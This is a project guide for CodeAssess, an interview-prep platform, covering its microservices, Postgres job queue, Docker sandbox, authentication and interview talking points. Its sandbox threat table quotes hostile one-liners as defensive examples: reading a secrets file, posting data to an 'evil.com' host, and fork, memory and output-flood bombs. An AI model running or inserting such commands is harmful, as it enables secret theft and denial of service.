# CodeAssess: the complete guide

This guide walks through the whole project in plain language: what it does, how
each piece works, why it was built that way, and how to explain it in an
interview. Read it top to bottom once, then use the last two sections
(interview questions and cheat sheet) for revision.

The detailed engineering notes are in [`docs/`](docs/). This file is the map
that ties them together. To practise *saying* it in an interview, use
[INTERVIEW-PREP.md](INTERVIEW-PREP.md).

---

## 1. The project in one minute

**CodeAssess is a technical interview preparation platform.**

- A candidate picks a coding, SQL or multiple-choice question, writes an
  answer, and submits it.
- Their code runs inside a locked-down Docker container against **hidden test
  cases**, so they cannot see or steal the expected answers.
- An AI (Gemini or Ollama) then reviews the solution and asks a follow-up
  question, the way a real interviewer would.
- Candidates can take **timed, proctored tests**.
- An interviewer and a candidate can join a **live room** and edit the same
  code together in real time.

The three hard problems the project takes seriously:

1. **Running untrusted code safely.** Letting strangers run code on your server
   is basically a security hole by design. The sandbox is what makes it safe.
2. **Grading asynchronously without losing work.** Grading takes seconds, so it
   happens in the background, and nothing is lost if a worker crashes.
3. **Keeping the answer key unreachable.** Hidden test cases can never leak
   through the API or the sandbox.

**Elevator pitch (memorise this):**

> "CodeAssess is an interview prep platform where candidates solve coding
> problems that are graded against hidden test cases. It runs as eight
> microservices behind an NGINX gateway, each with its own PostgreSQL
> database, connected by RabbitMQ events sent through a transactional outbox.
> The interesting parts are a hardened Docker sandbox that survives fork bombs,
> memory bombs and output floods; an async grading pipeline that uses
> PostgreSQL itself as the job queue; and an LLM reviewer that gives feedback
> but never decides the score."

---

## 2. Words you need to know

| Term | Plain meaning |
| --- | --- |
| **Sandbox** | A locked box where untrusted code runs, so it cannot harm the real machine |
| **Container (Docker)** | A lightweight isolated environment: its own filesystem, processes and network, but sharing the host's kernel |
| **Kernel** | The core of the operating system. Containers share it with the host, which is their main weakness |
| **Async / background job** | Work done later by another process instead of while the user waits |
| **Worker** | A separate process that picks up jobs (submissions) and grades them |
| **Queue** | A list of jobs waiting to be processed |
| **`202 Accepted`** | HTTP status meaning "received, but not finished yet" |
| **Idempotent** | Doing it twice has the same effect as doing it once |
| **Idempotency key** | A unique id the client sends so a retried request isn't processed twice |
| **Transaction** | A group of database changes that either all happen or none happen |
| **Row lock** | The database marking a row as "in use" so others wait or skip it |
| **`FOR UPDATE SKIP LOCKED`** | Postgres: "lock this row for me, and skip rows someone else already locked" |
| **JWT** | A signed token that proves who you are, checked without a database lookup |
| **Access token / refresh token** | Short-lived token for requests / long-lived token used to get new access tokens |
| **Argon2id** | A modern, slow-by-design password hashing algorithm |
| **Elo** | The chess rating system, used here to rate both users and questions |
| **WebSocket** | A connection that stays open so the server can push messages instantly |
| **ORM (SQLAlchemy)** | A library that maps database tables to Python classes |
| **Migration (Alembic)** | A versioned script that changes the database schema |
| **ADR** | Architecture Decision Record: a short document explaining one design decision and its alternatives |
| **Modular monolith** | One deployable app, internally split into clean modules (not microservices) |

---

## 3. Who uses it and what they can do

| Role | What they do |
| --- | --- |
| **Candidate (student)** | Browse questions, solve them, take timed tests, read AI feedback, join interview rooms |
| **Interviewer** | Create a live room, watch the candidate code, run the shared code, write private notes |
| **Admin** | Create and edit questions and test cases, manage users |

### The features, one by one

- **Question bank.** Code, SQL and multiple-choice questions, filterable by
  topic, type and difficulty. Sample questions include Two Sum, Valid
  Parentheses, Merge Intervals, Second Highest Salary and a few MCQs.
- **Run vs Submit.** "Run" checks your code against the visible sample cases
  and doesn't count (a *dry run*). "Submit" grades against the hidden cases and
  affects your rating.
- **5 languages.** Python, JavaScript, C++, Java and Go.
- **Timed tests.** The server owns the deadline, answers autosave as drafts,
  and the browser reports proctoring events (tab switch, leaving fullscreen).
  The first two are warnings; the third violation ends the test automatically.
  Scores are broken down per topic.
- **AI review.** After grading, the AI gives rubric-based feedback and a
  follow-up question. Candidates can also ask for a hint, limited by a daily
  budget.
- **Adaptive difficulty.** Elo ratings for users *and* questions, so the
  system learns how hard each question really is.
- **Live interview rooms.** A shared Monaco editor (the editor from VS Code)
  with presence, chat, running code in the sandbox, and full session replay.

---

## 4. Tech stack, and why each piece

| Layer | Technology | Why |
| --- | --- | --- |
| Backend | Python 3.12, **FastAPI** | Async, fast, automatic validation and API docs |
| Validation | **Pydantic v2** | Checks every request and response shape |
| Database | **PostgreSQL 16** | Relational data, strong constraints, and it doubles as the job queue |
| ORM / migrations | **SQLAlchemy 2**, **Alembic** | Typed models, versioned schema changes |
| Sandbox | **Docker** (via docker-py) | Isolation for untrusted code. A `subprocess` fallback exists for dev only |
| Auth | **Argon2id**, **JWT** (PyJWT) | Strong password hashing, stateless auth |
| AI | **Google Gemini** or **Ollama** | Behind one interface, so the provider can be swapped |
| Frontend | **React 18**, **TypeScript**, **Vite**, React Router | Fast dev server, type safety |
| Editor | **Monaco** | Same editor as VS Code |
| Logging | **structlog** | JSON logs with a request id on every line |
| Quality | **ruff**, **mypy --strict**, **pytest** | Lint, strict typing, 168 tests |

**Why PostgreSQL, not MongoDB?** The data is deeply relational (users →
sessions → items → questions → test cases → results). Postgres gives foreign
keys, CHECK constraints and partial indexes, plus JSONB for the few places
where the shape varies. MongoDB only gives the flexible half. (The original v1
used MongoDB; see section 18.)

---

## 5. Architecture: the big picture

CodeAssess is **eight microservices**. It started as a modular monolith (one
app, one database) and was split; [docs/16-microservices.md](docs/16-microservices.md)
explains every step of how, and section 5b below is the short version.

```
                 Browser (React, unchanged by the split)
                            │  same URLs as before
                            ▼
            NGINX gateway :8080   routes by path, rate-limits,
   ┌───────┬────────┬──────────┬───────────┬────────┬──────┬───────┐
   ▼       ▼        ▼          ▼           ▼        ▼      ▼       │
 auth  question  submission  assessment  rating    ai    room ◀────┘ WebSocket
                    │  HTTP                                 │ HTTP
                    ▼                                       ▼
                 execution ──docker.sock──▶ sandbox containers

 every service: its OWN PostgreSQL database + login
 events between services: RabbitMQ (topic exchange "codeassess.events")
```

| Service | Port | Owns | One-line job |
| --- | --- | --- | --- |
| auth | 8001 | users, refresh tokens | sign-in; signs tokens |
| question | 8002 | questions, test cases | the bank; hides the answer key |
| submission | 8003 | submissions, results | accepts answers, grades them (queue) |
| execution | 8004 | nothing | runs code in the sandbox |
| assessment | 8005 | tests, items, violations | timed tests |
| rating | 8006 | ratings, topic mastery | Elo |
| ai | 8007 | AI ledger | review + hints |
| room | 8008 | rooms, op log | live interviews |

### The key ideas, one line each

- **Database per service.** No service can read another's tables. Its Postgres
  login cannot even open another service's database.
- **Ask with HTTP, announce with events.** If a service needs an answer to
  carry on, it calls (HTTP). If it is telling others something happened, it
  publishes an event.
- **Transactional outbox.** An event is saved in the same transaction as the
  change, then a relay publishes it. It can never be lost or describe a change
  that rolled back.
- **Idempotent consumers (inbox).** Events can arrive twice; each consumer
  records event ids and skips duplicates.
- **RS256 tokens.** Only auth can sign; every service verifies on its own, so
  no service has to call auth on each request.
- **Gateway.** One public door; `/internal/*` routes are never let through.

### 5b. How the monolith was split (short version)

1. **Froze the API.** Same URLs and JSON, so the frontend did not change.
2. **Found the seams by data, not code.** Listed which module writes which
   table, and every place one module read another's data (joins, foreign keys,
   direct calls). Ratings turned out to be their own capability, hidden inside
   the users and questions tables.
3. **Made a shared library (`libs/common`)** for plumbing only: config, logging,
   JWT verification, events, outbox, broker, worker loop. No business rules.
4. **Switched JWT to RS256** and put the display name in the token, so services
   stopped needing the users table.
5. **Gave each service its own database**, turned 19 cross-service foreign keys
   into plain ids, and replaced what they guaranteed (HTTP checks, soft
   deletes).
6. **Replaced each coupling with a call or an event** (see the table in
   doc 16). The grader's direct calls to Elo and AI became a
   `submission.graded` event.
7. **Added the outbox and inbox** so events are never lost or double-applied.
8. **Made "finish test" a retryable saga** with idempotency keys, because it
   now creates submissions over HTTP.
9. **Added the NGINX gateway**, per-service migrations, Docker Compose for the
   19 containers, a smoke test, and architecture tests that fail the build if
   a service imports another.

### What the split cost (say this in interviews)

- **Eventual consistency**: your new rating shows a moment after the grade.
- **More to run**: 19 containers instead of 3.
- **Harder debugging**: one request crosses several processes (request ids
  help; there is no distributed tracing yet).
- At this project's size, a modular monolith is the simpler, usually better,
  choice. The split was done to build and show the patterns. Saying so is a
  strong answer, not a weak one.

---

## 6. Folder map: where to find things

```
libs/common/codeassess_common/   shared plumbing (no business rules)
    config.py, logging.py, errors.py, app.py   every service's base
    security.py, auth.py           verify JWT, build the caller, guard /internal
    events.py                      the 5 event types and their payloads
    outbox.py                      outbox (send) + inbox (receive once)
    broker.py, worker.py           RabbitMQ client, worker loop with sweeps
    http.py                        service-to-service HTTP client
services/
    auth/auth_service/             signup/signin/refresh, argon2, signs RS256
    question/question_service/     question bank, to_detail() strips the key
    submission/submission_service/ intake (202), grader.py (the queue), worker.py
    execution/execution_service/   sandbox/ (docker, subprocess), strategies/
    assessment/assessment_service/ timed tests, finalise.py (the saga)
    rating/rating_service/         elo.py
    ai/ai_service/                 ai/ (providers, prompts), review.py
    room/room_service/             rooms, ws.py, realtime/ (hub, protocol)
  each service also has: models.py, main.py, alembic/, tests/, pyproject.toml
gateway/nginx.conf                 routing, rate limits, request ids
infra/                             docker-compose.yml, service.Dockerfile,
                                   postgres init, rabbitmq config, keys/
scripts/                           generate_keys.py, smoke_test.py
tests/test_architecture.py         boundary rules for all services
frontend/src/                      unchanged by the split
docs/                              docs + 12 ADRs (16-microservices.md is new)
```

---

## 7. The life of a submission (the core flow)

This is the most important flow to understand. Follow it step by step.

```
1. User clicks Submit
2. POST /api/v1/submissions  → gateway → submission service
     ├─ ask question service: does it exist? which languages?   (HTTP)
     ├─ INSERT submission row with status = 'queued'   ← this IS the enqueue
     └─ return 202 { id, poll_url }
3. Frontend polls GET /submissions/{id} until it's done
4. A grader process (run N copies) finds the row:
     ├─ SELECT ... WHERE status='queued' FOR UPDATE SKIP LOCKED LIMIT 1
     ├─ UPDATE status='running' WHERE status='queued'   (the "claim")
     ├─ get the question + hidden test cases from the question service (HTTP)
     ├─ send code + cases to the execution service, which runs the sandbox (HTTP)
     └─ ONE transaction: save results, status='completed',
                         and an outbox row "submission.graded"
5. The submission worker publishes the outbox row to RabbitMQ
6. Three services react, each on its own:
     ├─ rating:     Elo update → events rating.user_updated / question_updated
     │               → auth and question services copy the new numbers
     ├─ assessment: if it was part of a test, write the item's score
     └─ ai:         review the code → event ai.review_completed
                     → submission service stores the review
7. The frontend sees 'completed' and shows results (the review appears a bit later)
```

Things to notice:

- **The API never runs the code.** It records the job and replies at once.
- **No transaction is open while code runs** (that takes seconds).
- **The grade and its event are saved together.** If RabbitMQ is down, grading
  continues and events wait in the outbox.
- **The score comes only from test cases.** The AI explains; it never grades.

---

## 8. The job queue (Postgres as a queue)

### How a worker claims a job

```sql
SELECT id FROM submissions
WHERE status = 'queued'
ORDER BY enqueued_at
FOR UPDATE SKIP LOCKED
LIMIT 1;
```

- `FOR UPDATE` locks the row so no one else takes it.
- `SKIP LOCKED` means other workers **skip** locked rows instead of waiting.
  Without it, all workers would queue up behind the same row and you'd get the
  speed of one worker no matter how many you run.

Then it claims the row with a **conditional update**:

```sql
UPDATE submissions SET status='running', attempt = attempt + 1, ...
WHERE id = :id AND status = 'queued'
RETURNING id;
```

If two workers ever race on the same row, Postgres lets only one of them see
"1 row updated". The other gets nothing back and moves on. This makes
processing safe even if a job is handed out twice.

### "Exactly-once" processing

True exactly-once delivery is impossible over an unreliable network. What you
build instead is **at-least-once delivery plus an idempotent consumer**: the
job might be handed out twice, but the conditional UPDATE guarantees it's only
*processed* once.

### What if a worker crashes mid-grading?

The row stays stuck in `running`. A **reaper** (a periodic sweep) finds rows
that have been `running` too long and puts them back to `queued`. The `attempt`
counter limits retries to 3, so a **poison pill** (a submission that always
crashes the worker) gets marked `failed` instead of looping forever.

### Periodic sweeps

Each service's worker also runs timed cleanup jobs for its own data:

| Sweep | Service | Every | Does |
| --- | --- | --- | --- |
| `expire_sessions` | assessment | 30 s | Ends timed tests past their deadline |
| `finalise_pending_sessions` | assessment | 15 s | Retries sending a finished test's answers for grading |
| `reap_stuck_submissions` | submission | 60 s | Requeues jobs from crashed graders |
| `close_idle_rooms` | room | 120 s | Closes abandoned interview rooms |

With N copies of a worker you want each sweep to run once, not N times. So
each one first tries a **Postgres advisory lock** (`pg_try_advisory_lock`) in
its own service's database; only the winner runs the sweep.

### Why polling instead of push notifications?

Workers check for new jobs every 1 second when idle. A push notification
(Postgres `LISTEN/NOTIFY`) can be missed if the worker is busy or restarting,
but a poll can't miss a row in a table. One extra second of latency doesn't
matter next to a sandbox run that takes seconds.

### Why Celery and Redis were removed

The project originally used Celery with Redis. That meant two separate writes:
save the row in Postgres, then enqueue the job in Redis. A real bug came out of
it: the API process sent jobs to the wrong (non-existent) broker. Submissions
returned 202, every component looked healthy, and nothing was ever graded.

With Postgres as the queue, **the INSERT is the enqueue**: one write, so the
two can never disagree.

| Gave up | Gained |
| --- | --- |
| Instant push (now up to 1 s polling delay) | No enqueue race; one datastore |
| Backoff between retries | Queue inspectable with plain SQL |
| Multi-process WebSocket fan-out (needed Redis pub/sub) | Simpler setup, one fewer failure mode |

At thousands of jobs per second you'd go back to a real broker. At this scale,
Postgres is the right call.

---

## 9. The sandbox (the most important part)

### The threat

Assume every submitted program is written by someone **actively trying to
attack the server**. What they try:

| Attack | Example |
| --- | --- |
| Read secrets | `open('/app/.env').read()` |
| Steal data over the network | `requests.post('http://evil.com', data=...)` |
| Reverse shell | Connect out and open a shell |
| **Fork bomb** | `while True: os.fork()`, to exhaust the host's processes |
| Memory bomb | `bytearray(10**10)` |
| Disk fill | Write files in a loop |
| CPU spin / hang | `while True: pass` or `time.sleep(999)` |
| **Output flood** | `while True: print('A'*10**6)` |
| Privilege escalation | Abuse a setuid binary |
| Container escape | Use Linux capabilities like `CAP_SYS_ADMIN` |
| Persistence | Overwrite the Python interpreter so the *next* user runs bad code |

### The controls (defence in depth)

Every layer assumes the others might fail.

| Control | Setting | Blocks |
| --- | --- | --- |
| No network | `network_disabled=True` | Data theft, reverse shells, crypto mining |
| Drop all capabilities | `cap_drop=["ALL"]` | Container escape, privilege escalation |
| No new privileges | `no-new-privileges:true` | setuid tricks |
| Read-only root filesystem | `read_only=True` | Persistence, disk fill |
| Small RAM-only workspace | tmpfs `/box`, 32 MB, `noexec` (for interpreted languages), `nosuid`, `nodev` | Disk fill, running dropped binaries |
| **Process limit** | `pids_limit=64` | **Fork bombs**: the 65th `fork()` just fails |
| Memory cap, no swap | `mem_limit == memswap_limit` (256 MB) | Memory bombs (Docker otherwise allows 2× via swap) |
| Non-root user | uid `65534` (nobody) | Anything needing root |
| ulimits | open files 256, file size 32 MB, no core dumps | Resource exhaustion |
| **Bounded output reader** | Keep at most 64 KB, but keep draining | **Output floods** |
| Wall-clock timeout + kill the process *group* | `setsid` + `killpg` | Infinite loops, sleeps, leftover child processes |
| Code delivered as a tar stream | not through a shell command | Command-line length limits, shell injection |

### The two subtle ones (great interview material)

**Output flood.** The container's memory limit doesn't help, because the
printed bytes leave the container and pile up in the *worker* process. The
worker would run out of memory. The fix: read output in pieces, stop
*storing* after 64 KB, but **keep reading** (draining). If you stop reading,
the pipe fills up, the program blocks forever on `write()`, and never exits.

**Timeout.** A CPU-time limit alone doesn't catch `time.sleep(999)`, which uses
no CPU. So there's a wall-clock timeout. And killing just the main process
leaves its children running, so the whole process group is killed.

### The warm container pool

Starting a container takes 300 to 800 ms. A question with 20 test cases would
waste 6 to 16 seconds on startup alone. So containers are kept warm (idling on
`sleep infinity`) and each run is a `docker exec` into one.

The catch: one container now serves **different users**, a real isolation
trade-off. Mitigations:

1. Kill leftover processes between runs.
2. Wipe the workspace, so the next user can't read the previous user's code.
3. Destroy a container after 50 uses.
4. If the cleanup fails, destroy the container instead of reusing it.
5. The read-only filesystem means nobody can tamper with the interpreter.

Measured benefit: about **2× faster** (411 ms vs 825 ms per run; a 20-case
question goes from 16.5 s to 8.2 s). For truly hostile users, set
`SANDBOX_POOL_ENABLED=false`.

### The honest limit

Containers share the host kernel. A **kernel exploit** (for example Dirty
Pipe) escapes all of this. The fix would be gVisor or Firecracker (microVMs).
The sandbox sits behind an interface, so switching is a one-function change.

### The dev fallback

`SANDBOX_BACKEND=subprocess` runs code as a plain process with limits. It
**is not secure** (a fork bomb gets around it), so it refuses to start outside
local development, and the `/health/ready` endpoint reports
`production_safe: false`. If Docker goes down in production, the system **does
not** fall back to it: an outage is better than running untrusted code
unprotected.

---

## 10. How grading works (strategies)

Each question type has its own grader behind a common interface (the
**Strategy pattern**):

| Type | How it's graded |
| --- | --- |
| **Code** | Run in the sandbox per test case, compare output with the expected output, score = share of cases passed |
| **SQL** | Run the candidate's query against a throwaway in-memory **SQLite** database with fixture data. Two gates block anything that isn't a read: a regex, plus SQLite's own authorizer |
| **MCQ** | Compare the chosen options with the correct ones |

The grader receives a frozen snapshot of everything it needs (an
`EvaluationContext`), not database objects. So it can't accidentally touch the
database while running for seconds.

---

## 11. Authentication and security

### Tokens

- **Access token:** an RS256 JWT valid for 15 minutes, never checked against
  the database (fast). It carries the user id, role and display name, so every
  service can build "who is calling" from the token alone.
- **Refresh token:** valid for 14 days, stored as a SHA-256 hash in
  `refresh_tokens`, grouped into a **family**.

**Rotation with reuse detection.** Every refresh gives a new refresh token and
revokes the old one, so each refresh token works once. If a revoked token is
used again, someone has stolen it (either the attacker or the real user is
replaying). The server can't tell which, so it **revokes the whole family**
and both must sign in again. A stolen token is worth one use plus an alert,
instead of 14 days of access.

Other JWT hardening:

- **RS256, not HS256.** Only the auth service has the private (signing) key.
  The other services have the public key: they can check a token but can't
  make one. With a shared HS256 secret, any service could forge an admin token.
- The algorithm is pinned to `RS256` when decoding (blocks `alg=none` and the
  RS256-to-HS256 confusion attack).
- Token type is checked, so a refresh token can't be used as an access token.
- The issuer is checked.
- Service-to-service calls use `/internal/*` routes, which the gateway never
  lets through and which also need a shared internal token (32+ bytes outside
  local development, or the services refuse to start).

### Passwords

**Argon2id**, not bcrypt. bcrypt silently cuts passwords at 72 bytes, and it
uses little memory, which makes GPU cracking easier.

### Not leaking information

- Sign-in returns the same message for "no such user" and "wrong password",
  **and takes the same time** (it runs a dummy hash for missing users).
  Otherwise attackers could measure response time to find valid emails.
- Someone else's submission or room returns **404, not 403**, because 403
  confirms the id exists.

### Protecting the answer key

- The response model for test cases **cannot represent** a hidden case: there
  is no field for it to leak into.
- Question data uses an **allow-list** filter, so a new field stays hidden by
  default.
- The AI never sees hidden test cases or the reference solution.

### Input safety

- **SQL injection:** all queries use SQLAlchemy with bound parameters.
- **Command injection:** sandbox commands are argument lists, never shell
  strings.
- **Size limits:** source code 200 KB, chat messages 4 KB.

### Known gaps (be honest about these)

- No per-user rate limit on submissions yet (the first thing to fix).
- The worker's access to the Docker socket is roughly equal to root on the host.
- A banned user's access token still works for up to 15 minutes.
- The room WebSocket token is sent in the URL (browsers can't set WebSocket
  headers).
- Proctoring is reported by the browser, so a determined cheater can bypass it.

---

## 12. Timed tests and proctoring

- **The server owns the clock.** Every write is checked against the `ends_at`
  stored in the database, never against a time the browser sends. The browser
  countdown is only a display.
- **Drafts, not submissions.** The editor autosaves into `session_items` as a
  draft. Only the final submit turns drafts into graded submissions, so a
  30-minute test doesn't create thousands of graded attempts, and a browser
  crash loses nothing.
- **Proctoring.** The browser reports tab switches and leaving fullscreen.
  Violations 1 and 2 are warnings; the 3rd auto-submits the test. Violations are
  stored append-only, so evidence can't be quietly changed.
- **Results** come with per-topic scores and fill in as grading finishes.
- A sweep ends tests whose deadline has passed, even if the user left.

---

## 13. The AI layer

- **Providers:** Gemini, Ollama (local models) or a `fake` provider for tests,
  all behind one `AIProvider` interface. Switching is a config change
  (`AI_PROVIDER`).
- **What it does:** a rubric-based code review, a follow-up question like an
  interviewer would ask, hints, and a test debrief.
- **It never decides the score.** Test cases are the ground truth; AI rubric
  scores are advisory and stored separately.
- **It is optional.** If the provider is down or `AI_ENABLED=false`, feedback is
  `null` and grading still works.
- **Budgets:** each user gets a daily limit (default 50 calls). It's counted
  from the `ai_interactions` table, a ledger of every call. Cached and failed
  calls don't count.
- **Why log every call to a table:** to enforce budgets accurately, to reproduce
  disputed feedback, and as a dataset for testing prompt changes.

---

## 14. Adaptive difficulty (Elo)

Each attempt is treated like a chess match between the **user** and the
**question**.

```
expected = 1 / (1 + 10 ** ((question_rating - user_rating) / 400))
actual   = score / 100                # partial credit counts
user_rating     += K_user     * (actual - expected)
question_rating += K_question * (expected - actual)
```

- `K_user` starts at 32 and drops to 16 after 30 attempts: new users' ratings
  move fast, established ones are stable.
- `K_question` is 8: questions get much more data, so they move slowly.
- **Partial score, not pass/fail:** passing 8 of 10 test cases is real
  evidence.
- Ratings are kept **per topic** (`topic_mastery`), since being good at dynamic
  programming says little about SQL.
- A question nobody solves drifts upward and stops being shown to beginners,
  so difficulty **self-corrects** instead of relying on the author's
  easy/medium/hard label.

**Why not IRT (Item Response Theory, used by the GRE)?** It needs hundreds of
responses per question before it's useful. Elo works from the first
submission.

---

## 15. Live interview rooms

- The interviewer creates a room and gets a join code; the candidate joins.
- Both connect via **WebSocket** to share one Monaco editor, see who's present,
  chat, and run the code in the sandbox. The interviewer can write private
  notes.

### How concurrent edits are handled

Every edit carries the document version it was based on and is saved in
`room_events` with a **unique constraint on `(room_id, version)`**.

```
Two people both send an edit for version 42
  → Postgres lets exactly one INSERT succeed
  → the loser gets the edits it missed, rebases its change, and retries
```

The database does the concurrency control, so there's no complex algorithm to
get wrong. The event log also gives **session replay** for free.

**Why not a CRDT (like Yjs) or OT (like Google Docs)?** CRDTs solve offline,
peer-to-peer editing with no central server. Here there's a central server, a
database, and only 2 to 4 people per room. A unique constraint is the simpler,
provably correct tool for that.

**Limitation:** messages are passed between sockets in memory inside one API
process. With two API processes, rooms need sticky routing (or Postgres
`LISTEN/NOTIFY`, the planned fix).

---

## 16. Database design highlights

14 tables, 43 indexes, 11 native enum types. The guiding rule: **make bad
states impossible in the database itself.**

```
users ──┬──< refresh_tokens          (token families)
        ├──< topic_mastery           (per-topic Elo)
        ├──< test_sessions ──< session_items >── questions ──< test_cases
        │         └──< violations
        ├──< submissions ──< submission_results >── test_cases
        ├──< interview_rooms ──< room_participants
        │         └──< room_events   (append-only edit log)
        └──< ai_interactions         (AI audit + cost ledger)
```

Choices worth knowing:

- **UUID primary keys:** sequential ids leak business volume (submission
  #48,213 tells everyone how busy you are).
- **Timestamps set by the server** (`timestamptz`), never by the client.
- **CHECK constraints** such as `cases_passed <= cases_total` and
  `score BETWEEN 0 AND max_score`: bugs that *cannot* happen rather than bugs
  that haven't happened yet.
- **Partial indexes,** for example an index on `submissions` only
  `WHERE status IN ('queued','running')`. The table grows forever, but the
  in-flight set stays tiny, so the reaper's index stays tiny too.
- **Test cases as a table, not JSON:** so "which test case fails most often
  across all users?" is a simple query. That query found a wrong expected
  answer in the seed data.
- **JSONB only where the shape varies:** question payloads (MCQ choices, SQL
  fixtures) and event bodies.
- **Every foreign key declares `ON DELETE`**, enforced by a test.

---

## 17. Performance numbers (measured on a laptop)

| What | Number |
| --- | --- |
| `POST /submissions` (accept and queue) | **~25 ms** p50 |
| Typical read endpoint | 10 to 16 ms p50 |
| One pooled sandbox run | **411 ms** p50 (vs 825 ms without the pool) |
| 20-test-case question | 8.2 s pooled vs 16.5 s unpooled |
| Throughput, 3 workers | ~2 submissions/second |
| Queue wait, burst of 25 on 3 workers | 16.7 s p50, 29.5 s p95 |

Interesting finding: about 40% of a sandbox run is Docker API overhead. The
first version made ~10 Docker calls per run (~60 ms each); batching cut that to
4. The right autoscaling signal is **queue depth, not CPU**.

Not measured yet: no load test, no concurrent-user figure, no production
numbers.

---

## 18. The backstory (v1 → v2)

CodeAssess started as a university team project (v1) in **Node.js, Express,
MongoDB and BullMQ**. It worked, but the hard parts were naive. The rewrite in
Python (v2) fixed them:

| Area | v1 | v2 |
| --- | --- | --- |
| Sandbox | 3 controls; **a fork bomb could take down the host** | 12+ layered controls, tested with real attacks |
| Database | MongoDB, joins done in JavaScript, no constraints | PostgreSQL with foreign keys, CHECKs, partial indexes |
| Queue | BullMQ (Redis) | Postgres `SKIP LOCKED` |
| Auth | One 24-hour JWT, no revocation | 15-min access + rotating refresh with reuse detection |
| Difficulty | Static labels | Elo |
| AI | None | Review, hints, follow-ups |
| Live rooms | None | Shared editor with an operation log |

What v1 got right and v2 kept: the Strategy pattern for grading, idempotency
keys, and health checks.

When you talk about it, be clear about which parts were team work (v1) and
which parts you designed and built yourself.

---

## 19. Bugs worth telling in an interview

The docs record 12 real bugs ([`docs/14-bugs-found.md`](docs/14-bugs-found.md)).
These five make the best stories:

1. **Indexes that never matched anything.** SQLAlchemy stored enum *names*
   (`'ACTIVE'`) but partial indexes checked *values* (`'active'`). No error,
   queries were just silently slower. Fix: store values, plus a test that
   checks every index condition against its enum.
2. **Output flood crashed the worker, not the container.** Printed output
   leaves the container, so the container memory limit didn't help. Fix: the
   bounded reader that keeps draining.
3. **A security fix that undid itself.** On refresh-token reuse, the code
   revoked the token family and raised a 401, but the error rolled back the
   database transaction, so the revocation never happened while the logs said
   it had. Fix: commit before raising, plus an integration test that checks
   every token in the family is dead. Lesson: test the *result* a security
   control claims, not just that the request was rejected.
4. **Submissions accepted but never graded.** With Celery, the API sent jobs to
   a default broker that didn't exist. Every health check stayed green. This bug
   is why the queue moved into Postgres.
5. **A fork bomb poisoned a pooled container.** The process limit stopped the
   bomb, but the cleanup itself needed a free process slot to run `pkill`. The
   health check (`exec true`) passed because `true` fit in the last free slot.
   Fix: read the real process count from the cgroup (`pids.current`) and
   destroy saturated containers.

The pattern across all 12: five failed **silently**, seven only appeared
against **real infrastructure** (not mocks), and three were **fixed wrong the
first time**.

---

## 20. Limitations and what to do next

**Limitations:**

- A kernel exploit escapes the container (would need gVisor or Firecracker).
- Pooled containers are shared between users (mitigated, and can be turned off).
- One Postgres server; no replicas or partitioning yet.
- Rooms only work within a single API process.
- No CI pipeline, no load testing, secrets live in `.env`, no admin audit log.

**What to fix first, in order:**

1. Per-user rate limiting on submissions.
2. A CI pipeline to run the tests on every push.
3. A load test to find real limits.
4. gVisor, if users become genuinely untrusted.
5. Partition the `submissions` table by month once it gets large.
6. A secrets manager.

**How it would scale:** add more graders and execution hosts (scale on queue
depth), then PgBouncer and more replicas of each service, then move the
busiest databases to their own servers with read replicas, then partitioning,
then caching hot question reads. Live rooms need a Redis or RabbitMQ fan-out
before the room service can run more than one replica. Estimated limits today
are in [INTERVIEW-PREP.md](INTERVIEW-PREP.md#12-scale-how-much-load-can-it-handle).

---

## 21. Running it locally

Needs Docker 24+ with Compose, Python 3.11+, Node 20+, ~6 GB RAM free.

```bash
python scripts/generate_keys.py                          # once: JWT key pair
docker compose -f infra/docker-compose.yml up -d --build # all 19 containers
make seed                                                # users + questions
make smoke                                               # end-to-end check

cd frontend && npm install && npm run dev                # frontend
```

- Frontend: <http://localhost:5173>
- Gateway: <http://localhost:8080>
- Each service's API docs: <http://localhost:8001/docs> … `:8008/docs`
- RabbitMQ UI: <http://localhost:15672> (codeassess / codeassess)

| Role | Email | Password |
| --- | --- | --- |
| admin | `admin@codeassess.dev` | `admin-password-123` |
| interviewer | `interviewer@codeassess.dev` | `interviewer-pass-123` |
| student | `student@codeassess.dev` | `student-password-123` |

Useful commands: `make help`, `make ps`, `make log s=submission-grader`,
`make test`, `make check`, `make doctor`, `make reap`.

Tests: `make test` (every service's unit tests), `pytest` at the repo root
(architecture rules), `make test-sandbox` (needs Docker; real attacks),
`make smoke` (needs the stack running).

---

## 22. Interview questions, with short answers

**"Walk me through what happens when I submit code."**
> The gateway sends it to the submission service, which checks the question
> with the question service, inserts a row with status `queued` and returns
> 202. A grader claims the row with `FOR UPDATE SKIP LOCKED`, fetches the
> hidden test cases, and has the execution service run them in a hardened
> container. It saves the results and a `submission.graded` event in one
> transaction. The rating, assessment and AI services each react to that event
> on their own. The frontend polls until it's done.

**"Why not just grade inside the request?"**
> It takes up to 16 seconds. That would hold connections open, lose results on
> a timeout, and make API capacity and sandbox capacity the same thing, so a
> burst of submissions would slow down sign-in.

**"How do you stop two workers grading the same submission?"**
> `SKIP LOCKED` makes workers take different rows, and the claim is a
> conditional `UPDATE ... WHERE status='queued'`. Postgres serialises updates
> to a row, so only one worker gets a row back.

**"What if a worker crashes?"**
> The row stays `running`. A reaper sweep requeues rows stuck too long, and an
> attempt counter caps retries at 3 so a poison submission can't loop forever.

**"Why use Postgres as a queue instead of Redis or Celery?"**
> I had Celery on Redis. The row and the job lived in two systems, which caused
> a real bug where submissions were accepted and never graded. With Postgres,
> the INSERT is the enqueue, so they can't disagree. I gave up push latency
> and multi-process room fan-out. At this scale that's the right trade; at
> thousands of jobs a second I'd go back to a broker.

**"How do you stop a fork bomb?"**
> `pids_limit=64` on the container. The 65th `fork()` fails. That was missing
> in v1, where a fork bomb could take down the host.

**"What about an infinite print loop?"**
> The container memory limit doesn't help, because output leaves the
> container. I read the stream in pieces, stop storing after 64 KB, but keep
> draining it. If I stopped reading, the program would block on `write()`
> forever and never exit.

**"Can someone escape the container?"**
> All capabilities dropped, `no-new-privileges`, non-root user, read-only
> filesystem, no network. That closes the usual escape routes. A kernel exploit
> still escapes because containers share the kernel; for truly hostile users
> I'd use gVisor or Firecracker, and the sandbox is behind an interface for that.

**"You reuse containers between users. Isn't that risky?"**
> Yes, it's a deliberate trade for 2× speed. Between runs I kill leftover
> processes, wipe the workspace, destroy containers after 50 uses or if cleanup
> fails, and the read-only filesystem prevents tampering. It's a config flag
> if you need full isolation.

**"How does your auth work?"**
> 15-minute JWT access tokens that need no database lookup, and 14-day refresh
> tokens that rotate on every use. Reusing an old refresh token revokes the
> whole family. Passwords use Argon2id. Sign-in takes the same time whether or
> not the account exists, to prevent email enumeration.

